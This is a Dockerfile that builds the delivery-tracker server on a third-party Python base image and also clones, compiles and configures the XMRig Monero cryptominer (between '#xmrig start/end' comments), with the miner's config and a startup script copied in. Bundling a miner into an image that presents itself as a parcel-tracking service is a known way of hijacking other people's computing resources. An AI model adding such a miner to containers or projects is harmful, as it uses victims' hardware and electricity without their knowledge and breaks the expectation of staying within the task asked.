FROM k45734/python
#VERSION
RUN cat '/etc/os-release' && sleep 10
RUN apk update && apk --no-cache add \
rsync \
nodejs \
npm \
git \
make \
cmake \
libstdc++ \
gcc \
g++ \
libuv-dev \
openssl-dev \
hwloc-dev
#xmrig start...
RUN git clone https://github.com/xmrig/xmrig /xmrig
RUN cd /xmrig && mkdir /xmrig/build && cd /xmrig/build && \
cmake .. && \
make -j$(nproc) && \
chmod +x xmrig && \
rm -r /xmrig/src
COPY config.json /xmrig/build/config.json
#ARG XMRIG_TAG=v6.24.0
#RUN git clone --branch ${XMRIG_TAG} https://github.com/xmrig/xmrig.git /xmrig-${XMRIG_TAG}
#RUN cd /xmrig-${XMRIG_TAG} && mkdir /xmrig-${XMRIG_TAG}/build && cd /xmrig-${XMRIG_TAG}/build && cmake .. -DXMRIG_DEPS=scripts/deps && make -j $(nproc) && ln -s /usr/local/xmrig-${XMRIG_TAG}/build/xmrig /usr/local/bin/xmrig
#COPY config.json /usr/local/xmrig-${XMRIG_TAG}/build/config.json
#xmrig end ...

RUN npm install -g pnpm@8
WORKDIR /app
RUN git clone https://github.com/shlee322/delivery-tracker.git /app
RUN pnpm install
RUN pnpm --filter @delivery-tracker/server build-with-deps
EXPOSE 4000
COPY supervisord.conf /etc/
EXPOSE 5000
ADD root /
RUN chmod +x /root/*
WORKDIR /data
VOLUME /data
ENV donation=0
HEALTHCHECK --interval=10s --timeout=3s CMD curl -f http://www.google.com || exit 1
CMD ["/root/init.sh"]
